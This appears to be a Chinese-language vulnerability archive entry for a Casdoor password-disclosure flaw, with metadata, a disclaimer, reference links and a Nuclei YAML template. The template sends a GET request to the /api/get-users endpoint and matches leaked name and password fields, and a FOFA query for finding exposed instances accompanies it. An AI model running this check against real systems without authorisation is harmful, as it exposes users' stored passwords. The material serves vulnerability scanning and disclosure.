---
title: 'casdoor-users-password: Casdoor get-users Account Password Disclosure'
cve: ''
severity: 高危
type: ''
vendor: casbin
product: Casdoor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/casdoor-users-password.yaml
biupoc_url: https://poc.biu.life/ti/j-j4qh3j1a1gNf2ykSrs5xm_h9pPPtzYhHcvQmXPT9-xvJ26p53muIdmKFEIGb1_Uz90qBgfGvwVHv3-j3xEJlDMVXEgONXHuCMvfeqVIA
references:
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://gitee.com/xqdd/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://s4e.io/tools/casdoor-security-misconfiguration-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://gitee.com/mangfu26/nuclei-templates/blob/main/cves.json-checksum.txt
---

# casdoor-users-password: Casdoor get-users Account Password Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j-j4qh3j1a1gNf2ykSrs5xm_h9pPPtzYhHcvQmXPT9-xvJ26p53muIdmKFEIGb1_Uz90qBgfGvwVHv3-j3xEJlDMVXEgONXHuCMvfeqVIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Casdoor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Casdoor get-users Account Password is exposed.

## PoC

```yaml
id: casdoor-users-password

info:
  name: Casdoor get-users Account Password Disclosure
  author: DhiyaneshDk
  severity: high
  description: Casdoor get-users Account Password is exposed.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Casbin%20get-users%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md?plain=1
    - https://github.com/qingchenhh/qc_poc/blob/main/Goby/Casbin_get_users.go
  classification:
    cpe: cpe:2.3:a:casbin:casdoor:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: casbin
    product: casdoor
    fofa-query: title="Casdoor"
  tags: casdoor,exposure,misconfig,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/get-users?p=123&pageSize=123"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"name":'
          - '"password":'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203d8b9fb52fe38baebdae7258ed6be539f3dac56e8709226975752fee5b2881ee022100e87951372a580917957129fd0ce0dcda8304ef9b5382c28dd6b72dfc60f8f41b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_casdoor-users-password-casdoor-get-users-account-password-disclosure.yaml`](../../pocs/2025/2025_casdoor-users-password-casdoor-get-users-account-password-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/casdoor-users-password.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://gitee.com/xqdd/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://s4e.io/tools/casdoor-security-misconfiguration-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://gitee.com/mangfu26/nuclei-templates/blob/main/cves.json-checksum.txt
